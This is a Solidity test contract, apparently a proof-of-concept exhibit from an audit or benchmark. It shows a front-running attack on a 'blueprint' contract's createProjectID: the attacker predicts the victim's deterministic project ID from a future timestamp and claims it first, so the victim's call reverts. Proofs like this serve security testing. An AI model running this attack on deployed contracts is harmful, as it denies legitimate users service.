// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_334_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_specific_timing", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xA77AC);
        _attacker(attacker);
        _victim(victim);

        bytes memory data = abi.encodeWithSignature("createProjectID()");

        // Legitimate operation before attack: victim creates a project at T1.
        vm.warp(1000);
        vm.prank(victim);
        bool okBefore = _probe("victimCreateProjectID", address(blueprint), data);
        assertTrue(okBefore, "before should succeed");

        // Attacker pre-claims the victim's deterministic projectId for future timestamp T2.
        uint256 futureTs = 2000;
        bytes32 predicted = keccak256(abi.encodePacked(futureTs, victim, block.chainid));
        vm.warp(futureTs - 1);
        vm.prank(attacker);
        blueprint.createProjectIDAndProposalRequest(predicted, "x", "url");

        // Fresh legitimate operation after attack: victim's createProjectID at T2 now collides.
        vm.warp(futureTs);
        vm.prank(victim);
        bool okAfter = _probe("victimCreateProjectID", address(blueprint), data);
        assertFalse(okAfter, "after should revert");
    }
}
